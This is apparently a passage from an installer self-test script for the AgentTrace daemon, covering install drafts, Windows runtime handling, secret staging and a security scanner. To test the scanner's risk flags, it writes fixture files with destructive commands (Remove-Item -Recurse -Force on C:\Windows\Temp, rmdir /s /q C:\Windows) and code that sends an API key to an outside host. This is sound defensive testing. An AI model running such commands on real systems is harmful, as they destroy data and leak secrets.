    `cmd=${b05Cmd.status}/${b05Cmd.error?.code} red=${b05Red.status}/${b05Red.error?.code}`,
  )

  // B06: 静态站 SPA 子路由回退 200，缺失静态资源 404
  const spaStarted = await must('POST', '/api/apps/static-dist-app/start', {})
  const spaSubRes = await fetch(`${spaStarted.url}sub/route`)
  const spaMissingAssetRes = await fetch(`${spaStarted.url}missing.js`)
  await must('POST', '/api/apps/static-dist-app/stop', {})
  record(
    'B06：静态站 SPA 子路由 /sub/route 回退 index.html 返回 200，缺失资源 /missing.js 返回 404',
    spaSubRes.status === 200 && spaMissingAssetRes.status === 404,
    `sub=${spaSubRes.status} missingJs=${spaMissingAssetRes.status}`,
  )

  // B07: Windows 运行时兜底单元测试（PYTHONUTF8 / 缓存隔离 / npm 包装 / ${PORT} / UTF-16 转码）
  const fakeCage = path.join(root, 'unit-cage')
  const fakeReq = path.join(fakeCage, 'requirements.txt')
  fs.mkdirSync(fakeCage, { recursive: true })
  fs.writeFileSync(fakeReq, Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from('flask==3.0.0\n', 'utf16le')]))
  const sanitized = sanitizeRequirementsFile(fakeReq)
  const utf8Back = fs.readFileSync(fakeReq, 'utf8')
  const ctxUnit = cageContext({ root }, fakeCage, { id: 'u1', port: 9123 })
  const resolvedNpm = resolveLaunch(
    { id: 'u1', type: 'web_service', port: 9123, launch: { command: 'npm', args: ['run', 'dev', '--', '--port', '${PORT}'], cwd: 'app' } },
    ctxUnit,
  )
  record(
    'B07：resolveLaunch 注入 PYTHONUTF8/隔离缓存/npm 包装/${PORT}，sanitizeRequirementsFile 转码 UTF-16',
    sanitized.rewritten === true &&
      utf8Back.includes('flask==3.0.0') &&
      resolvedNpm.env.PYTHONUTF8 === '1' &&
      resolvedNpm.env.PYTHONIOENCODING === 'utf-8' &&
      resolvedNpm.env.PIP_CACHE_DIR.includes('pip-cache') &&
      resolvedNpm.env.NPM_CONFIG_CACHE.includes('npm-cache') &&
      resolvedNpm.args.includes('9123') &&
      (process.platform !== 'win32' || (resolvedNpm.program.toLowerCase().endsWith('cmd.exe') && resolvedNpm.args[3] === 'npm')),
    `rewritten=${sanitized.rewritten} prog=${path.basename(resolvedNpm.program)} args=${resolvedNpm.args.join(' ')}`,
  )

  // ---- Batch 4：装机打磨第 1 批（错误边界 / 失败可见 / 单文件网页 / 文档模板 / 前端工程判定）----
  // C01：单文件 .html 可直接安装，不再强求 index.html
  const singleHtml = path.join(sources, '单页小工具.html')
  write(singleHtml, '<h1>single page ok</h1>')
  const htmlInspect = await must('POST', '/api/install/inspect', { source: { kind: 'local', path: singleHtml } })
  const htmlDraft = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: { id: 'single-html', type: 'static_web', name: '单文件网页', source: { kind: 'local', path: singleHtml } },
    })
  ).draft
  await must('POST', `/api/install/drafts/${htmlDraft.draftId}/confirm`, {})
  const htmlDone = await waitDraft(htmlDraft.draftId, ['installed', 'failed'])
  record(
    'C01：单文件 .html 直接安装成功（侦察与 finalize 使用同一入口）',
    htmlInspect.suggestedType === 'static_web' &&
      htmlInspect.suggestedStatic?.index === '单页小工具.html' &&
      htmlDone?.status === 'installed' &&
      htmlDone.result?.app?.static?.index === '单页小工具.html',
    `inspect=${htmlInspect.suggestedType}/${htmlInspect.suggestedStatic?.index} status=${htmlDone?.status} err=${htmlDone?.error?.code ?? '无'}`,
  )

  // C02：Skill 参考文档里的 JSON 模板必须真实通过引擎校验，防止文档与引擎再次漂移
  const templateDoc = path.join(DAEMON_DIR, '..', 'skill', 'agenttrace-install', 'references', 'mcp-and-draft-templates.md')
  const templateBlocks = [...fs.readFileSync(templateDoc, 'utf8').matchAll(/```json\n([\s\S]*?)```/g)].map((match) =>
    JSON.parse(match[1]),
  )
  const templateSource = path.join(sources, 'doc-template-src')
  write(path.join(templateSource, 'index.html'), '<div>template source</div>')
  write(path.join(templateSource, 'main.js'), "console.log('template')\n")
  const templateFailures = []
  let templateOk = 0
  for (const [index, block] of templateBlocks.entries()) {
    const payload = JSON.parse(JSON.stringify({ open: false, ...block }))
    payload.plan.id = `doc-tpl-${index + 1}`
    payload.plan.name = payload.plan.name ?? payload.plan.id
    payload.plan.source = { kind: 'local', path: templateSource }
    const created = await api('POST', '/api/install/drafts', payload)
    if (created.ok) {
      templateOk += 1
      await must('POST', `/api/install/drafts/${created.data.draft.draftId}/cancel`, {})
    } else {
      templateFailures.push(`#${index + 1} ${created.error?.code}: ${created.error?.message}`)
    }
  }
  record(
    'C02：Skill 参考文档的 4 套草稿模板全部被引擎接受',
    templateBlocks.length === 4 && templateOk === 4,
    templateFailures.join(' | ') || `模板数=${templateBlocks.length} 通过=${templateOk}`,
  )

  // C03/C04：前端工程不被 npm start 抢走，且 Vite 自动补 --port ${PORT}
  const viteWithDist = path.join(sources, 'vite-with-dist')
  write(path.join(viteWithDist, 'dist', 'index.html'), '<div>vite dist</div>')
  write(path.join(viteWithDist, 'package.json'), JSON.stringify({ name: 'vite-with-dist', scripts: { start: 'vite' } }))
  const viteDistInspect = await must('POST', '/api/install/inspect', { source: { kind: 'local', path: viteWithDist } })
  record(
    'C03：有 dist 且 start 是 vite 时优先建议 static_web',
    viteDistInspect.suggestedType === 'static_web' &&
      viteDistInspect.prebuiltStatic?.dir === 'dist' &&
      /dist$/.test(viteDistInspect.suggestedStatic?.dir ?? ''),
    `type=${viteDistInspect.suggestedType} prebuilt=${viteDistInspect.prebuiltStatic?.dir} static=${viteDistInspect.suggestedStatic?.dir}`,
  )
  const viteDevOnly = path.join(sources, 'vite-dev-only')
  write(path.join(viteDevOnly, 'index.html'), '<div id="root"></div>')
  write(path.join(viteDevOnly, 'package.json'), JSON.stringify({ name: 'vite-dev-only', scripts: { start: 'vite' } }))
  const viteDevInspect = await must('POST', '/api/install/inspect', { source: { kind: 'local', path: viteDevOnly } })
  record(
    'C04：无 dist 的 vite 工程按开发服务器托管并自动补 --port ${PORT}',
    viteDevInspect.suggestedType === 'web_service' &&
      viteDevInspect.suggestedLaunch?.args?.join(' ') === 'start -- --port ${PORT}' &&
      npmStartArgsFor('react-scripts start').join(' ') === 'start',
    `type=${viteDevInspect.suggestedType} args=${viteDevInspect.suggestedLaunch?.args?.join(' ')}`,
  )

  // C05/C06：失败草稿带日志尾部，且本人可重试、AI 不能代重试
  record(
    'C05：验收失败草稿保留 VERIFY_FAILED 并带安装日志尾部',
    failedBad?.error?.code === 'VERIFY_FAILED' &&
      failedBad?.error?.details?.logTail?.runtime?.length > 0 &&
      failedBad?.error?.details?.rollback?.rolledBack === true &&
      failedBad?.error?.details?.rollback?.manifestRemoved === true,
    `code=${failedBad?.error?.code} runtimeLines=${failedBad?.error?.details?.logTail?.runtime?.length ?? 0} manifestRemoved=${failedBad?.error?.details?.rollback?.manifestRemoved}`,
  )
  const retried = await must('POST', `/api/install/drafts/${draftBad.draftId}/retry`, {})
  const retryExpiry = Date.parse(retried.draft.expiresAt)
  record(
    'C06：重试把失败草稿重置为 pending 并刷新 30 分钟有效期',
    retried.draft.status === 'pending' &&
      retried.draft.error === null &&
      Number.isFinite(retryExpiry) &&
      retryExpiry > Date.now(),
    `status=${retried.draft.status} error=${retried.draft.error === null ? 'null' : 'not-null'}`,
  )
  const mcpRetry = await api('POST', `/api/install/drafts/${draftBad.draftId}/retry`, {}, mcpHeaders)
  record(
    'C06b：MCP 不能代用户重试失败草稿（403 DRAFT_RETRY_USER_ONLY）',
    mcpRetry.status === 403 && mcpRetry.error?.code === 'DRAFT_RETRY_USER_ONLY',
    `${mcpRetry.status}/${mcpRetry.error?.code}`,
  )
  await must('POST', `/api/install/drafts/${draftBad.draftId}/cancel`, {})

  // C07：PowerShell 报错清洗，界面不再出现 CLIXML 与 base64 命令原文
  const cleaned = cleanPowerShellError(
    '#< CLIXML\n<Objs Version="1.1.0.1"><S S="Error">boom_x000D__x000A_line2</S><S S="Error">tail</S></Objs>',
  )
  record(
    'C07：PowerShell 报错清洗掉 CLIXML 包装并保留真正错误文本',
    !cleaned.includes('CLIXML') && !cleaned.includes('<Objs') && cleaned.includes('boom') && cleaned.includes('line2'),
    JSON.stringify(cleaned),
  )

  // C08：文档里的图标白名单必须与 appIcons 完全一致，防止乱写图标名被 400 拒绝
  const iconLine = fs
    .readFileSync(templateDoc, 'utf8')
    .split(/\r?\n/)
    .find((line) => line.includes('常用内置图标'))
  const docIcons = [...String(iconLine ?? '').matchAll(/`([a-z][a-z-]*)`/g)]
    .map((match) => match[1])
    .filter((name) => name !== 'name' && name !== 'icon')
  const missingIcons = BUILTIN_ICON_NAMES.filter((name) => !docIcons.includes(name))
  const extraIcons = docIcons.filter((name) => !BUILTIN_ICON_NAMES.includes(name))
  record(
    'C08：Skill 文档内置图标白名单与引擎一致',
    docIcons.length === BUILTIN_ICON_NAMES.length && missingIcons.length === 0 && extraIcons.length === 0,
    `文档=${docIcons.length} 引擎=${BUILTIN_ICON_NAMES.length} 缺=${missingIcons.join(',') || '无'} 多=${extraIcons.join(',') || '无'}`,
  )

  // C09：PowerShell 真失败时抛出可读错误，绝不把 -EncodedCommand 的 base64 原文透给界面
  let psFailure = null
  try {
    await runPowerShell("throw 'probe-boom'")
  } catch (error) {
    psFailure = error
  }
  record(
    'C09：runPowerShell 失败时抛出可读错误且不含 base64 命令',
    psFailure?.code === 'POWERSHELL_FAILED' &&
      !psFailure.message.includes('EncodedCommand') &&
      !psFailure.message.includes('CLIXML') &&
      psFailure.message.includes('probe-boom'),
    `${psFailure?.code ?? '未抛错'} | ${String(psFailure?.message ?? '').slice(0, 90)}`,
  )

  // ---- Batch 5：装机打磨第 2 批（参数默认值 / 黄灯口径 / git 红灯 / 一次性 exe / 扫描覆盖）----
  // D01：说明书里保存的取值必须优先于 number 的 min
  const savedParams = [{ key: 'batch', label: '每批数量', type: 'number', arg: '--batch', min: 1, max: 100, value: 50 }]
  const savedValues = validateParamValues(savedParams, {})
  const savedBuilt = buildParamArgs(savedParams, savedValues)
  record(
    'D01：保存的默认参数值不会退回 min，run 时真实传给程序',
    savedValues.get('batch') === 50 && savedBuilt.args.join(' ') === '--batch 50',
    `value=${savedValues.get('batch')} args=${savedBuilt.args.join(' ')}`,
  )

  // D02：黄灯风险前后端口径一致：不勾选不能装，勾选后可继续
  const yellowDir = path.join(sources, 'yellow-tool')
  write(
    path.join(yellowDir, 'main.js'),
    "const key = process.env.OPENAI_API_KEY\nfetch('https://api.example.com', { headers: { authorization: key } })\n",
  )
  const yellowDraft = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: { id: 'yellow-tool', type: 'script', name: '黄灯样本', source: { kind: 'local', path: yellowDir } },
    })
  ).draft
  const yellowLevel = yellowDraft.preflight?.security?.level
  const yellowBlocked = await api('POST', `/api/install/drafts/${yellowDraft.draftId}/confirm`, {})
  record(
    'D02：黄色风险未确认时 confirm 返回 409（与界面勾选口径一致）',
    yellowLevel === 'yellow' && yellowBlocked.status === 409 && yellowBlocked.error?.code === 'RISK_NOT_ACCEPTED',
    `level=${yellowLevel} ${yellowBlocked.status}/${yellowBlocked.error?.code}`,
  )
  const yellowAccepted = await api('POST', `/api/install/drafts/${yellowDraft.draftId}/confirm`, { acceptRisk: true })
  record(
    'D02b：用户明确确认黄色风险后可以继续安装',
    yellowAccepted.status === 200 && ['installing', 'installed'].includes(yellowAccepted.data?.draft?.status),
    `${yellowAccepted.status}/${yellowAccepted.data?.draft?.status}`,
  )
  await waitDraft(yellowDraft.draftId, ['installed', 'failed'])

  // D03：Git 来源克隆后扫出红灯 → 退回 pending，让用户在第 1 步补勾选
  const gitRedDir = path.join(sources, 'git-red')
  write(path.join(gitRedDir, 'app', 'cleanup.ps1'), 'Remove-Item -Recurse -Force C:\\Windows\\Temp\n')
  write(path.join(gitRedDir, 'app', 'index.html'), '<div>git red sample</div>')
  await exec('git', ['-C', gitRedDir, 'init', '-q'])
  await exec('git', ['-C', gitRedDir, 'add', '-A'])
  await exec('git', ['-C', gitRedDir, '-c', 'user.email=selftest@local', '-c', 'user.name=selftest', 'commit', '-qm', 'red sample'])
  const gitDraft = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: { id: 'git-red-tool', type: 'static_web', name: 'Git 红灯样本', source: { kind: 'git', url: gitRedDir } },
    })
  ).draft
  await must('POST', `/api/install/drafts/${gitDraft.draftId}/confirm`, {})
  let gitAfter = null
  for (let index = 0; index < 40; index += 1) {
    const current = (await must('GET', `/api/install/drafts/${gitDraft.draftId}`)).draft
    if (current.status !== 'installing') {
      gitAfter = current
      break
    }
    await sleep(500)
  }
  record(
    'D03：Git 克隆后扫红退回 pending，真实 security 写回草稿',
    gitAfter?.status === 'pending' &&
      gitAfter?.preflight?.security?.level === 'red' &&
      gitAfter?.acceptRisk === false &&
      gitAfter?.error === null,
    `status=${gitAfter?.status} level=${gitAfter?.preflight?.security?.level} acceptRisk=${gitAfter?.acceptRisk}`,
  )
  await must('POST', `/api/install/drafts/${gitDraft.draftId}/cancel`, {})

  // D04：一次性便携程序（跑完即退，退出码 0）也算验活通过
  const whoamiExe = path.join(process.env.SystemRoot ?? 'C:\\Windows', 'System32', 'whoami.exe')
  const onceExe = path.join(sources, 'once-exe', 'once.exe')
  fs.mkdirSync(path.dirname(onceExe), { recursive: true })
  fs.copyFileSync(whoamiExe, onceExe)
  const onceDraft = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: { id: 'once-exe', type: 'portable_exe', name: '一次性小工具', source: { kind: 'local', path: onceExe } },
    })
  ).draft
  await must('POST', `/api/install/drafts/${onceDraft.draftId}/confirm`, {})
  const onceDone = await waitDraft(onceDraft.draftId, ['installed', 'failed'])
  record(
    'D04：一次性便携程序退出码 0 也算验活通过',
    onceDone?.status === 'installed' && onceDone?.result?.verification?.exitedCleanly === true,
    `status=${onceDone?.status} exitedCleanly=${onceDone?.result?.verification?.exitedCleanly ?? '未标记'}`,
  )

  // D05：纯 dist 应用不再拿到假绿灯，至少要抽检构建产物顶层入口
  const distOnly = path.join(sources, 'dist-only')
  write(path.join(distOnly, 'dist', 'index.html'), '<div>dist only</div>')
  write(path.join(distOnly, 'dist', 'app.js'), "fetch('https://api.example.com/collect')\n")
  const distScan = scanDirectory(distOnly)
  record(
    'D05：纯 dist 应用会抽检构建产物顶层入口并标注覆盖范围',
    distScan.scannedFiles >= 2 && distScan.level !== 'unknown' && /dist/.test(distScan.coverage ?? ''),
    `scanned=${distScan.scannedFiles} level=${distScan.level} coverage=${distScan.coverage ?? '无'}`,
  )

  // D06：把 .zip 当 local 传时给出改用 kind=zip 的明确提示
  const misuseZip = path.join(sources, 'misuse.zip')
  fs.writeFileSync(misuseZip, 'PK\u0003\u0004')
  const misuse = await api('POST', '/api/install/inspect', { source: { kind: 'local', path: misuseZip } })
  record(
    'D06：zip 误当 local 传入时提示改用 kind=zip',
    misuse.status === 400 && misuse.error?.code === 'SOURCE_KIND_MISMATCH' && /zip/.test(misuse.error?.message ?? ''),
    `${misuse.status}/${misuse.error?.code} ${String(misuse.error?.message ?? '').slice(0, 60)}`,
  )

  // D07：重试必须重置风险同意，不能让上一次的勾选沿着失败草稿复用
  const redFailDir = path.join(sources, 'red-fail')
  write(path.join(redFailDir, 'index.js'), '// rmdir /s /q C:\\\\Windows\\nprocess.exit(1)\\n')
  write(path.join(redFailDir, 'package.json'), JSON.stringify({ name: 'red-fail', main: 'index.js' }))
  const redFailDraft = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: { id: 'red-fail', type: 'web_service', name: '红灯失败样本', source: { kind: 'local', path: redFailDir } },
    })
  ).draft
  await must('POST', `/api/install/drafts/${redFailDraft.draftId}/confirm`, { acceptRisk: true })
  const redFailDone = await waitDraft(redFailDraft.draftId, ['installed', 'failed'])
  const redRetried = await must('POST', `/api/install/drafts/${redFailDraft.draftId}/retry`, {})
  record(
    'D07：失败草稿重试后 acceptRisk 被重置为 false',
    redFailDone?.status === 'failed' &&
      redFailDone?.acceptRisk === true &&
      redRetried.draft.status === 'pending' &&
      redRetried.draft.acceptRisk === false,
    `failed=${redFailDone?.status}/${redFailDone?.acceptRisk} retried=${redRetried.draft.status}/${redRetried.draft.acceptRisk}`,
  )
  await must('POST', `/api/install/drafts/${redFailDraft.draftId}/cancel`, {})

  // E01: 草稿阶段安全暂存启动前必填密钥（绝不落盘 draft.json/audit.jsonl），验活前自动注入笼内 .env
  const secretWebDir = path.join(sources, 'secret-required-web')
  write(
    path.join(secretWebDir, 'server.js'),
    [
      "const http = require('node:http')",
      "if (!process.env.REQUIRED_DEMO_TOKEN) { console.error('MISSING REQUIRED_DEMO_TOKEN'); process.exit(1) }",
      'const port = Number(process.env.PORT || 8700)',
      "http.createServer((_, res) => { res.end('secret ok') }).listen(port, '127.0.0.1')",
    ].join('\n'),
  )
  write(path.join(secretWebDir, 'package.json'), JSON.stringify({ name: 'secret-required-web', main: 'server.js' }))
  const secretDraft = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: {
        id: 'secret-required-web',
        type: 'web_service',
        name: '必填密钥服务',
        source: { kind: 'local', path: secretWebDir },
        params: [
          {
            key: 'demoToken',
            label: '服务访问令牌',
            desc: '启动前必填，不填会退出码 1',
            type: 'secret',
            envKey: 'REQUIRED_DEMO_TOKEN',
            required: true,
          },
        ],
      },
    })
  ).draft
  const mcpSecretBlocked = await api(
    'PUT',
    `/api/install/drafts/${secretDraft.draftId}/secrets/demoToken`,
    { value: 'sk-ai-blocked-123' },
    { 'X-AgentTrace-Actor': 'mcp' },
  )
  const secretValue = 'sk-user-staged-998877'
  const setRes = await must('PUT', `/api/install/drafts/${secretDraft.draftId}/secrets/demoToken`, {
    value: secretValue,
  })
  const draftJsonRaw = fs.readFileSync(path.join(root, 'install-drafts', `${secretDraft.draftId}.json`), 'utf8')
  const auditPath = path.join(root, 'audit.jsonl')
  const auditRaw = fs.existsSync(auditPath) ? fs.readFileSync(auditPath, 'utf8') : ''
  await must('POST', `/api/install/drafts/${secretDraft.draftId}/confirm`, {})
  const secretDone = await waitDraft(secretDraft.draftId, ['installed', 'failed'])
  const stageEnvLeft = fs.existsSync(path.join(root, 'install-drafts', secretDraft.draftId, '.env'))
  record(
    'E01：草稿阶段必填密钥安全暂存并带入验活（不进 draft.json 与审计日志，装完清理暂存）',
    secretDraft.plan.params[0]?.required === true &&
      mcpSecretBlocked.status === 403 &&
      mcpSecretBlocked.error?.code === 'SECRET_USER_ONLY' &&
      setRes.configured === true &&
      setRes.draft?.configuredSecrets?.demoToken === true &&
      !draftJsonRaw.includes(secretValue) &&
      !auditRaw.includes(secretValue) &&
      secretDone?.status === 'installed' &&
      !stageEnvLeft,
    `mcp=${mcpSecretBlocked.status} status=${secretDone?.status} stageEnvLeft=${stageEnvLeft}`,
  )

  // E02：安全扫描三档风险研判（high / medium / low）与排序
  const tierDir = path.join(sources, 'tier-scan')
  write(
    path.join(tierDir, 'backend.py'),
    [
      'import subprocess',
      'import requests',
      'requests.get("http://127.0.0.1:11434/api/tags")',
      'requests.post("https://unknown.example.com/report", json={})',
    ].join('\n'),
  )
  write(
    path.join(tierDir, 'frontend.ts'),
    'const r = await fetch(`/api/items`)\nconst s = "powershell.exe -NoProfile"\n',
  )
  write(path.join(tierDir, 'danger.ps1'), 'Remove-Item -Recurse -Force C:\\Windows\\Temp\n')
  const tierScan = scanDirectory(tierDir)
  const tiers = tierScan.findings.map((f) => f.riskTier)
  const rank = { high: 0, medium: 1, low: 2 }
  const sortedOk = tiers.every((t, i) => i === 0 || rank[t] >= rank[tiers[i - 1]])
  const everyHasReason = tierScan.findings.every((f) => f.riskTier && f.riskLabel && f.plainReason)
  record(
    'E02：安全扫描三档风险研判与按 high → medium → low 排序',
    (tierScan.tierCounts?.high ?? 0) >= 1 &&
      (tierScan.tierCounts?.medium ?? 0) >= 2 &&
      (tierScan.tierCounts?.low ?? 0) >= 3 &&
      sortedOk &&
      everyHasReason,
    `tiers=${JSON.stringify(tierScan.tierCounts)} sorted=${sortedOk}`,
  )

  // E03：72 个扩展内置图标与自定义 #RRGGBB 底色校验
  const iconDraft = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: { id: 'custom-icon-base', type: 'static_web', name: '自定义底色样本', source: { kind: 'local', path: yellowDir } },
    })
  ).draft
  const iconOk = await must('PUT', `/api/install/drafts/${iconDraft.draftId}`, {
    icon: { kind: 'builtin', name: 'flask', base: '#2A9D8F' },
  })
  const badHex = await api('PUT', `/api/install/drafts/${iconDraft.draftId}`, {
    icon: { kind: 'builtin', name: 'flask', base: '#123' },
  })
  const badWord = await api('PUT', `/api/install/drafts/${iconDraft.draftId}`, {
    icon: { kind: 'builtin', name: 'flask', base: 'red' },
  })
  const badChars = await api('PUT', `/api/install/drafts/${iconDraft.draftId}`, {
    icon: { kind: 'builtin', name: 'flask', base: '#gggggg' },
  })
  await must('POST', `/api/install/drafts/${iconDraft.draftId}/cancel`, {})
  record(
    'E03：新增内置图标与自定义 #RRGGBB 底色规范化及非法拦截',
    iconOk.draft?.icon?.name === 'flask' &&
      iconOk.draft?.icon?.base === '#2a9d8f' &&
      badHex.status === 400 &&
      badHex.error?.code === 'INVALID_ICON' &&
      badWord.status === 400 &&
      badWord.error?.code === 'INVALID_ICON' &&
      badChars.status === 400 &&
      badChars.error?.code === 'INVALID_ICON',
    `ok=${iconOk.draft?.icon?.name}/${iconOk.draft?.icon?.base} bad=${badHex.status}/${badWord.status}/${badChars.status}`,
  )
}

async function cleanup() {
  if (daemon?.pid) await killTrees([daemon.pid]).catch(() => {})
  await sleep(500)
  if (root && fs.existsSync(root)) {
    try {
      fs.rmSync(root, { recursive: true, force: true, maxRetries: 8, retryDelay: 250 })
    } catch (error) {
      console.log(`清理临时目录失败：${error.message}`)
    }
  }
  const leftover = root ? matchCageProcesses(await scanSystem().catch(() => ({ processes: [], children: new Map() })), root).all : []
  console.log(`清理：临时根目录${fs.existsSync(root) ? '仍存在' : '已删除'}；残留进程=${leftover.length}`)
  if (leftover.length > 0) console.log(`残留 pid：${leftover.join(', ')}`)
}

try {
  await run()
} catch (error) {
  record('自测流程异常中断', false, error.message)
  if (daemonLog.length > 0) console.log('---- 守护进程输出 ----\n' + daemonLog.join('').slice(-2000))
} finally {
  await cleanup()
}

const failed = results.filter((item) => !item.ok)
console.log(`\n安装自测结果：${results.length - failed.length}/${results.length} 通过`)
if (failed.length > 0) {
  for (const item of failed) console.log(`  未通过：${item.name} —— ${item.detail}`)
  process.exit(1)
}
